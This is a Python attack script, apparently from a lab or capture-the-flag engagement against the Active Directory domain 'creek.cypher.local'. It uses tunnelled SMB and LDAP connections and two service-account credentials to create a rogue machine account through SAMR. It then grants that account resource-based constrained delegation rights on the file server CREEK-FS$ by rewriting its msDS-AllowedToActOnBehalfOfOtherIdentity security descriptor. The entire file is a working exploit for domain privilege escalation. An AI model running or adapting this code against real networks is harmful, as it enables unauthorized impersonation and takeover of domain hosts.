#!/usr/bin/env python3
"""Create machine account via SAMR (over 1446 SMB tunnel) then set msDS-AllowedToActOnBehalfOfOtherIdentity on CREEK-FS$."""
import ldap3
from ldap3.protocol.formatters.formatters import format_sid
from impacket.smbconnection import SMBConnection
from impacket.dcerpc.v5 import transport, samr
from impacket.ldap import ldaptypes

BASE = 'DC=creek,DC=cypher,DC=local'
BOT = 'RBCDBOT$'
BOT_PW = '[redacted]'
TARGET = 'CREEK-FS$'


def samr_create(user, pw):
    smb = SMBConnection('127.0.0.1', '127.0.0.1', sess_port=1446, timeout=30)
    smb.login(user, pw, 'creek.cypher.local')
    print('SMB login ok:', user)
    rpct = transport.SMBTransport('127.0.0.1', filename=r'\samr', smb_connection=smb)
    dce = rpct.get_dce_rpc()
    dce.connect()
    dce.bind(samr.MSRPC_UUID_SAMR)
    r = samr.hSamrConnect5(dce, '\\\\192.168.140.30\x00',
                           samr.SAM_SERVER_ENUMERATE_DOMAINS | samr.SAM_SERVER_LOOKUP_DOMAIN)
    serv = r['ServerHandle']
    er = samr.hSamrEnumerateDomainsInSamServer(dce, serv)
    doms = [x['Name'] for x in er['Buffer']['Buffer']]
    print('domains:', doms)
    sel = [d for d in doms if d.lower() != 'builtin'][0]
    dsid = samr.hSamrLookupDomainInSamServer(dce, serv, sel)['DomainId']
    print('domain sid:', dsid.formatCanonical() if hasattr(dsid, 'formatCanonical') else dsid)
    dh = samr.hSamrOpenDomain(dce, serv, samr.DOMAIN_LOOKUP | samr.DOMAIN_CREATE_USER, dsid)['DomainHandle']
    rid = None
    try:
        cr = samr.hSamrCreateUser2InDomain(dce, dh, BOT, samr.USER_WORKSTATION_TRUST_ACCOUNT, samr.USER_FORCE_PASSWORD_CHANGE)
        rid = cr['RelativeId']
        uh = cr['UserHandle']
        print('created', BOT, 'rid', rid)
    except Exception as e:
        print('create err (maybe exists):', repr(e)[:300])
        lk = samr.hSamrLookupNamesInDomain(dce, dh, [BOT])
        rid = lk['RelativeIds']['Element'][0]
        uh = samr.hSamrOpenUser(dce, dh, samr.USER_FORCE_PASSWORD_CHANGE, rid)['UserHandle']
    samr.hSamrSetPasswordInternal4New(dce, uh, BOT_PW)
    print('password set for', BOT)
    dce.disconnect()
    smb.logoff()
    return rid


def bind_ldap(user, pw, port=1447):
    srv = ldap3.Server('127.0.0.1', port=port, get_info=None, connect_timeout=20)
    return ldap3.Connection(srv, user=user, password=pw, authentication=ldap3.SIMPLE, auto_bind=True)


def create_empty_sd():
    sd = ldaptypes.SR_SECURITY_DESCRIPTOR()
    sd['Revision'] = b'\x01'
    sd['Sbz1'] = b'\x00'
    sd['Control'] = 32772
    sd['OwnerSid'] = ldaptypes.LDAP_SID()
    sd['OwnerSid'].fromCanonical('S-1-5-32-544')
    sd['GroupSid'] = b''
    sd['Sacl'] = b''
    acl = ldaptypes.ACL()
    acl['AclRevision'] = 4
    acl['Sbz1'] = 0
    acl['Sbz2'] = 0
    acl.aces = []
    sd['Dacl'] = acl
    return sd


def create_allow_ace(sid):
    nace = ldaptypes.ACE()
    nace['AceType'] = ldaptypes.ACCESS_ALLOWED_ACE.ACE_TYPE
    nace['AceFlags'] = 0x00
    acedata = ldaptypes.ACCESS_ALLOWED_ACE()
    acedata['Mask'] = ldaptypes.ACCESS_MASK()
    acedata['Mask']['Mask'] = 983551
    acedata['Sid'] = ldaptypes.LDAP_SID()
    acedata['Sid'].fromCanonical(sid)
    nace['Ace'] = acedata
    return nace


def main():
    rid = None
    for u, p in (('svc-sssd', '[redacted]'), ('svc-bkpexec', '[redacted]')):
        try:
            rid = samr_create(u, p)
            break
        except Exception as e:
            print('samr with', u, 'failed:', repr(e)[:300])

    # LDAP: get bot sid
    c = bind_ldap('svc-sssd@creek.cypher.local', '[redacted]')
    c.search(BASE, '(sAMAccountName=%s)' % BOT, attributes=['sAMAccountName', 'objectSid'])
    if not c.entries:
        print('bot not in LDAP; abort')
        return
    bot_sid = format_sid(c.entries[0].entry_attributes_as_dict['objectSid'][0])
    print('bot dn:', c.entries[0].entry_dn, 'sid:', bot_sid)

    c2 = bind_ldap('svc-bkpexec@creek.cypher.local', '[redacted]')
    c2.search(BASE, '(sAMAccountName=%s)' % TARGET, attributes=['sAMAccountName', 'msDS-AllowedToActOnBehalfOfOtherIdentity'])
    if not c2.entries:
        print('target missing; abort')
        return
    t = c2.entries[0]
    print('target dn:', t.entry_dn)
    raw = t.entry_attributes_as_dict.get('msDS-AllowedToActOnBehalfOfOtherIdentity')
    if raw and isinstance(raw, list) and raw[0]:
        sd = ldaptypes.SR_SECURITY_DESCRIPTOR(data=bytes(raw[0]))
        print('existing ACEs:', [(a['Ace']['Sid'].formatCanonical(), hex(a['Ace']['Mask']['Mask'])) for a in sd['Dacl'].aces])
    else:
        sd = create_empty_sd()
    have = [a['Ace']['Sid'].formatCanonical() for a in sd['Dacl'].aces]
    if bot_sid not in have:
        sd['Dacl'].aces.append(create_allow_ace(bot_sid))
    ok = c2.modify(t.entry_dn, {'msDS-AllowedToActOnBehalfOfOtherIdentity': [(ldap3.MODIFY_REPLACE, [sd.getData()])]})
    print('modify:', ok, c2.result.get('result'), c2.result.get('message'))
    c2.search(BASE, '(sAMAccountName=%s)' % TARGET, attributes=['msDS-AllowedToActOnBehalfOfOtherIdentity'])
    raw = c2.entries[0].entry_attributes_as_dict.get('msDS-AllowedToActOnBehalfOfOtherIdentity') if c2.entries else None
    if raw and isinstance(raw, list) and raw[0]:
        sd2 = ldaptypes.SR_SECURITY_DESCRIPTOR(data=bytes(raw[0]))
        print('readback ACEs:', [(a['Ace']['Sid'].formatCanonical(), hex(a['Ace']['Mask']['Mask'])) for a in sd2['Dacl'].aces])
    else:
        print('readback empty/denied')


if __name__ == '__main__':
    main()
